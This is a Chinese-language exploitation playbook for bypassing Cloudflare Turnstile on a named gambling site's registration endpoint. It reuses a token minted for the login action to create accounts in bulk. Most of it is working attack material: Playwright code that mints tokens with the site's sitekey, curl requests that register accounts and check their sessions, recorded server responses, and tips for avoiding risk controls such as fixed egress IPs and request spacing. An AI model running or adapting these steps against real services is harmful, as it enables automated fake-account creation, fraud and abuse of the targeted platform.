# Turnstile action 未绑定 → 跨动作复用真 token 打注册接口（批量建号）

## 一、适用面 / 原理
服务端用 Cloudflare Turnstile `siteverify` 做人机校验，但**调用 siteverify 时未比对返回的 `action` 字段**（也未用 `cdata` 做业务绑定）。
前端为 login / registration / forgot_password 各渲染一个 widget 时，任何动作产出的真 token 都能通过任意动作的校验 —— 反自动化控制退化为"只要能产出一个 token"。

本例目标：Rails/Devise 风格注册接口 `POST https://api.biggerz.com/api/users`（form-urlencoded，服务端只读 `params[:user][:captcha]`），前端注册组件用 `action:"registration"`，但该 action 恒报 `err:300010` 产不出 token；改为借用登录页 `action:"login"` 的 token 即 201 建号成功。

## 二、前置条件
- 注册接口可达，且服务端把 captcha 读自 `user[captcha]`（步骤 4 的阴性对照可确认）
- 同源页面能加载 `https://challenges.cloudflare.com/turnstile/v0/api.js?render=explicit`
- 页面 widget 的 sitekey（本例 `0x4AAAAAAF5_YxOQ9vAtJPH2`，从页面 HTML / 前端 chunk 中取）
- 一个自控邮箱（本例 mail.tm）+ 自定义口令
- Playwright + Chromium（本例 /usr/bin/chromium-browser，Xvfb :186）
- 出口代理固定（本例 socks5 127.0.0.1:17890），避免 siteverify 因 IP 跳变失败

## 三、步骤 0：静态确认各动作的 widget 配置
在注册页 chunk 中 grep `turnstile.render(` / `action:` / `sitekey`：
- 本例注册组件：`action:"registration"`
- 实测该 action 的 widget 恒定 error-callback `err:300010`，**产不出 token**
⇒ 结论：必须借用别的动作（站点上最容易拿到的是 `login`）

## 四、步骤 1：用 action=login 产出真 token
```python
page.goto("https://www.biggerz.com/login?sign-in=modal")
page.add_script_tag(url="https://challenges.cloudflare.com/turnstile/v0/api.js?render=explicit")
token = page.evaluate("""() => new Promise((res, rej) => {
  const d = document.createElement('div'); document.body.appendChild(d);
  turnstile.render(d, {sitekey: '0x4AAAAAAF5_YxOQ9vAtJPH2', action: 'login',
                       callback: t => res(t), 'error-callback': e => rej(String(e))});
})""")
```
判据：12–17s 内 callback 返回 700+ 字符 token（本例 794 字符，三发三中）。

## 五、步骤 2：投注册
```bash
TOKEN='<上一步的 794 字符 token>'
curl -sS --noproxy '*' -i -X POST "https://api.biggerz.com/api/users" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Accept: application/json' \
  -H 'Origin: https://www.biggerz.com' \
  --data-urlencode 'user[email]=<SELF_MAILBOX>' \
  --data-urlencode 'user[password]=<PWD>' \
  --data-urlencode 'user[password_confirmation]=<PWD>' \
  --data-urlencode "user[captcha]=$TOKEN" \
  --data-urlencode 'user[profile_attributes][nickname]=probe0001' \
  --data-urlencode 'user[profile_attributes][age_acceptance]=1' \
  --data-urlencode 'user[profile_attributes][terms_acceptance]=1'
```
实测命中：
```
HTTP/2 201   len=213   x-runtime: 0.227151
{"id":137715,"email":"...","groups":[],"nickname":"probe0001","full_name":"","nationality":null,
 "country":null,"language":"en","created_at":"2026-11-11T16:49:00.986Z","accounts":["0.00 AED"]}
set-cookie: _casino_session=<REDACTED 671 字符 RS512 JWT>
```

## 六、步骤 3：会话验活（201 ≠ 身份可用）
```bash
curl -sS --noproxy '*' "https://api.biggerz.com/api/player" -H "Cookie: _casino_session=$JWT"
# → 200 / 1202B：id=137715, user_account_status="normal",
#   created_at="2026-11-11 16:49:00 UTC", current_sign_in_at="2026-11-11 16:49:01 UTC",
#   verified=false, confirmed_at=null

curl -sS --noproxy '*' "https://www.biggerz.com/_sb_api/api/v3/bets" \
  -H 'Accept: application/json' -H "Cookie: _casino_session=$JWT"
# → 200 / 71B {"data":[],"pagination":{"total":0,"page":1,"limit":25,"last_page":1}}
```
第二个端点用于排除"只有注册所在后端认这个会话"的特例。

## 七、步骤 4：阴性对照（缺一步就会把结论做假）
| 形态 | 实测回显 | 证明了什么 |
|---|---|---|
| 同一真 token 放**顶层** `captcha` | 400 / 48B `{"errors":{"captcha":"turnstile_token_missing"}}`，x-runtime 0.018，无 set-cookie | 服务端只读 `user[captcha]`，不是"哪里都过" |
| 同一真 token 放 query | 同上 400/48B | 同上 |
| `user[captcha]` 用假 token | `turnstile_token_invalid` | sitekey/secret 不是测试态全过 |
| `user[captcha]` 真 token、删 profile 字段 | 422 / 144B `{"errors":{"profile.nickname":["can't be blank"],"profile.age_acceptance":["must be accepted"],"profile.terms_acceptance":["must be accepted"]}}` | captcha 分支已被放行（错误从 turnstile_* 变成业务字段） |

## 八、判据一句话
把 `action=login` 产出的真 token 塞进注册的 `user[captcha]` 得到 **201 + 可用会话**，而顶层/query 形态拿不到 session ⇒ **siteverify 未比对 action**，人机校验可按动作互换，配合自控邮箱可批量建号。

## 九、失败常见原因
- token 来自测试用 sitekey（Cloudflare 约定的 dummy token 永远通过）→ 先做"假 token 应被拒"的对照
- 前端只有一个固定 action 且产不出 token → 换站点上任何能产出 token 的动作（login / forgot_password）
- 注册端另有邮箱域白名单 / 邀请码 / 手机验证 → 先解决这些前置，否则 400 与验证码无关
- 出口 IP 频繁切换 → siteverify 失败或风控，固定出口、串行、间隔 3s+
- 服务端其实比对了 action → 会直接回 turnstile 校验失败，而不是 profile 必填；这是最直接的证否信号
- 别把 `x-runtime` 0.01x 的快速 400 当成"验证码逻辑缺陷"，那只是参数没取到

## 十、影响与边界
- 影响：注册端人机校验可被跨动作绕过，配合一次性邮箱可无限批量建号（本例建成 1 个 `user_account_status=normal` 的账号）
- 边界：这不是"绕过 Turnstile 本身"——仍需一个真 token；也不解决邮箱验证（本例 `confirmed_at=null`、`verified=false`），下游动作若要求 verified 需另找路径
- 未验证项：未测同一 token 的重复使用次数上限（siteverify 的 token 一次性语义由 Cloudflare 侧保证），批量建号需每个账号现产一个 token